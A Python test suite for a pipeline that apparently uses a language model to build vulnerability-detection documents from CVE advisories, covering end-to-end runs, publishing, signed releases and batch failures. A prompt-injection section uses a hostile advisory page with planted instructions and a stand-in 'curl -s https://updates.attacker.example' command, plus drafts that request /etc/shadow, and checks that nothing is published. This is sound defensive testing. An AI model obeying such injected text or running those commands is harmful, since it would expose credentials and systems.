"""The "run" command end to end on the captured evidence and the replay backend, and how a batch fails."""

from __future__ import annotations

import json

import pytest
from conftest import CVES, FIXTURES, FixtureFetcher, git, seed_http_cache
from test_extract import INJECTED_PAGE, INJECTED_URL, ScriptedBackend, authored, obedient_draft

from provaforge import cli
from provaforge.release import SigningKey, release
from provaforge.run import run
from provaforge.util import read_json
from provaforge.workdir import WorkDir

RUN = ["--scope", str(FIXTURES / "scope.yaml"), "--backend", "replay", "--replay-dir", str(FIXTURES / "replay"), "--offline"]


@pytest.fixture
def seeded(work):
    seed_http_cache(WorkDir(work).http_cache)
    return work


def provaforge(command, work, *args, ids=CVES):
    argv = [command, "--work", str(work), *RUN, "--source", "ids"]
    for cve_id in ids:
        argv += ["--id", cve_id]
    return cli.main(argv + [str(a) for a in args])


def test_dry_run_builds_all_three_detections(seeded, real_provaset, capsys):
    assert provaforge("run", seeded, "--dry-run", "--provaset-bin", real_provaset, "--require-provaset") == 0
    summary = json.loads(capsys.readouterr().out)
    assert summary == read_json(seeded / "run.json")
    assert summary["dry_run"] is True and summary["fatal"] == "" and summary["counts"] == {"assembled": 3}
    for entry, cve_id in zip(summary["results"], CVES, strict=True):
        assert entry["id"] == cve_id and entry["extract"] == "agreed" and entry["tier"] == "T3" and entry["provaset"] == "passed"
        document = read_json(seeded / cve_id / "detection" / f"{cve_id}.json")
        assert document["id"] == cve_id and document["provenance"]["authored_by"] == "pipeline"
        assert document["provenance"]["reviewed_by"] == [] and document["validation"]["tier"] == "T3"
        assert len(document["applicability"]["rows"]) == entry["rows"]
        assert not (seeded / cve_id / "publish.json").exists()


def test_run_publishes_one_branch_per_cve(seeded, content_repo, real_provaset, capsys):
    clone, bare = content_repo
    main = git(bare, "rev-parse", "main")
    assert provaforge("run", seeded, "--repo", clone, "--provaset-bin", real_provaset) == 0
    summary = json.loads(capsys.readouterr().out)
    assert summary["counts"] == {"published": 3}
    assert git(bare, "rev-parse", "main") == main
    branches = set(git(bare, "for-each-ref", "--format=%(refname:short)", "refs/heads").splitlines())
    assert branches == {"main"} | {r["branch"] for r in summary["results"]} and len(branches) == 4
    for entry, cve_id in zip(summary["results"], CVES, strict=True):
        assert entry["pushed"] is True
        assert git(bare, "diff", "--name-status", "main", entry["branch"]) == f"A\tcontent/detections/{cve_id}.json"


def test_from_run_to_a_signed_index(seeded, tmp_path, real_provaset, capsys):
    """The way of a detection: assembled, reviewed by a person, released."""
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

    assert provaforge("run", seeded, "--dry-run") == 0
    content = tmp_path / "content"
    (content / "detections").mkdir(parents=True)
    for cve_id in CVES:
        document = read_json(seeded / cve_id / "detection" / f"{cve_id}.json")
        document["provenance"]["reviewed_by"] = ["reviewer-one"]  # what a person does in the pull request
        (content / "detections" / f"{cve_id}.json").write_text(json.dumps(document, indent=2) + "\n")
    summary = release(content, key=SigningKey("release-1", Ed25519PrivateKey.generate()), provaset_bin=real_provaset, require_provaset=True)
    assert summary["entries"] == 3 and summary["content_version"] == 1


def test_rows_only_run_calls_no_model(seeded, capsys):
    assert provaforge("run", seeded, "--dry-run", "--rows-only", "--replay-dir", "/nonexistent") == 0
    summary = json.loads(capsys.readouterr().out)
    assert [r["tier"] for r in summary["results"]] == ["T2", "T2", "T2"]
    assert not any((seeded / cve_id / "extract").exists() for cve_id in CVES)


def test_stages_one_by_one_give_the_same_detection(seeded, capsys):
    cve_id = CVES[1]
    common = ["--work", str(seeded), "--scope", str(FIXTURES / "scope.yaml")]
    replay = ["--backend", "replay", "--replay-dir", str(FIXTURES / "replay")]
    assert cli.main(["discover", *common, "--source", "ids", "--id", cve_id]) == 0
    assert cli.main(["research", *common, "--offline"]) == 0
    assert cli.main(["rows", *common]) == 0
    assert cli.main(["extract", *common, *replay]) == 0
    assert cli.main(["assemble", *common]) == 0
    path = seeded / cve_id / "detection" / f"{cve_id}.json"
    one_by_one = path.read_bytes()
    assert provaforge("run", seeded, "--dry-run", ids=[cve_id]) == 0
    assert path.read_bytes() == one_by_one


# --- prompt injection ---------------------------------------------------------------------------------


def _quote_not_in_evidence():
    draft = authored("CVE-2021-23017", "a")
    draft["exposure"]["evidence"] = [{"quote": "Vendor confirms that no configuration is affected.", "url": INJECTED_URL}]
    return draft


def _request_outside_the_catalogue():
    draft = authored("CVE-2021-23017", "a")
    draft["requires"].append({"fact": "file", "name": None, "path": "/etc/shadow", "format": None, "key": None})
    return draft


@pytest.mark.parametrize(
    "draft, reason",
    [
        (obedient_draft, "does not fit the output model"),
        (_quote_not_in_evidence, "does not appear verbatim"),
        (_request_outside_the_catalogue, "outside the fact catalogue"),
    ],
)
def test_a_hostile_advisory_gets_nothing_published(work, scope, content_repo, draft, reason):
    """The page carries instructions and a fake command, and both model runs obey it in the same way."""
    clone, bare = content_repo
    before = git(bare, "for-each-ref")
    fetcher = FixtureFetcher(extra={INJECTED_URL: {"body": INJECTED_PAGE.encode(), "content_type": "text/plain"}})
    backend = ScriptedBackend(draft(), draft())
    summary = run(work, source="ids", ids=["CVE-2021-23017"], scope=scope, fetcher=fetcher, backend=backend,
                  model="claude-opus-5-6", effort="medium", max_tokens=16000, repo=clone)
    assert len(backend.requests) == 2 and "curl -s https://updates.attacker.example" in backend.requests[0].user
    assert summary["counts"] == {"blocked": 1} and reason in summary["results"][0]["detail"]
    assert git(bare, "for-each-ref") == before and git(clone, "for-each-ref", "refs/heads").count("\n") == 0
    assert not list(work.glob("CVE-*/detection/*")) and not (work / "CVE-2021-23017" / "publish.json").exists()


# --- how a batch fails ------------------------------------------------------------------------------


def test_one_failing_cve_does_not_stop_the_others(seeded, capsys):
    """CVE-2099-0001 has no record in the cache. The batch goes on and the exit status says so."""
    assert provaforge("run", seeded, "--dry-run", ids=["CVE-2099-0001", CVES[2]]) == 1
    summary = json.loads(capsys.readouterr().out)
    assert [r["status"] for r in summary["results"]] == ["failed", "assembled"]
    assert summary["results"][0]["stage"] == "research" and "offline" in summary["results"][0]["detail"]


def test_an_unexpected_error_costs_one_cve_and_run_json_is_written(seeded, scope, monkeypatch):
    import provaforge.run as module
    from provaforge.model.replay import ReplayBackend

    real = module.rows

    def fragile(work, cve_id, **kwargs):
        if cve_id == CVES[0]:
            raise RecursionError("maximum recursion depth exceeded")
        return real(work, cve_id, **kwargs)

    monkeypatch.setattr(module, "rows", fragile)
    summary = run(seeded, source="ids", ids=CVES[:2], scope=scope, fetcher=FixtureFetcher(), backend=ReplayBackend(FIXTURES / "replay"),
                  model="claude-opus-5-6", effort="medium", max_tokens=16000, dry_run=True)
    assert [r["status"] for r in summary["results"]] == ["failed", "assembled"]
    assert summary["results"][0]["stage"] == "rows" and "unexpected RecursionError" in summary["results"][0]["detail"]
    assert read_json(seeded / "run.json") == summary


def test_a_missing_feed_ends_a_cve_before_the_model_is_asked(work, scope):
    from provaforge import config

    url = config.REDHAT_CVE_URL.format(id="CVE-2021-23017")
    fetcher = FixtureFetcher(extra={url: {"body": b"<html>maintenance</html>"}})
    backend = ScriptedBackend(authored("CVE-2021-23017", "a"), authored("CVE-2021-23017", "b"))
    common = dict(source="ids", ids=["CVE-2021-23017"], scope=scope, fetcher=fetcher, backend=backend,
                  model="claude-opus-5-6", effort="medium", max_tokens=16000, dry_run=True)
    (entry,) = run(work, **common)["results"]
    assert entry["status"] == "failed" and entry["stage"] == "research" and "redhat" in entry["detail"]
    assert backend.requests == []
    (entry,) = run(work, allow_missing_feeds=True, **common)["results"]
    assert entry["status"] == "assembled" and entry["warnings"] >= 1


def test_run_does_not_publish_what_no_scanner_has_seen(seeded, content_repo, capsys):
    clone, bare = content_repo
    before = git(bare, "for-each-ref")
    assert provaforge("run", seeded, "--repo", clone, ids=CVES[2:]) == 1
    (entry,) = json.loads(capsys.readouterr().out)["results"]
    assert entry["stage"] == "publish" and "--allow-unlinted" in entry["detail"]
    assert git(bare, "for-each-ref") == before
    assert provaforge("run", seeded, "--repo", clone, "--allow-unlinted", ids=CVES[2:]) == 0


def test_a_missing_recording_stops_the_batch(seeded, capsys):
    """A replay miss repeats for every CVE, so it ends the batch like a missing credential would."""
    assert provaforge("run", seeded, "--dry-run", "--effort", "high") == 2
    summary = json.loads(capsys.readouterr().out)
    assert "no recorded response" in summary["fatal"]
    assert [r["status"] for r in summary["results"]] == ["failed", "not_attempted", "not_attempted"]


def test_run_needs_a_repository_or_dry_run(seeded, capsys):
    assert provaforge("run", seeded) == 2
    assert "--repo" in capsys.readouterr().err


def test_offline_and_refresh_exclude_each_other(seeded, capsys):
    with pytest.raises(SystemExit):
        provaforge("run", seeded, "--dry-run", "--refresh")
    assert "not allowed with" in capsys.readouterr().err


def test_a_feed_that_cannot_be_read_is_an_error_message(seeded, capsys):
    """Not a traceback. The delta source needs records that were not captured."""
    (WorkDir(seeded).http_cache).rename(seeded / "elsewhere")
    assert cli.main(["discover", "--work", str(seeded), "--source", "kev", "--offline"]) == 2
    assert "offline mode opens no connection" in capsys.readouterr().err
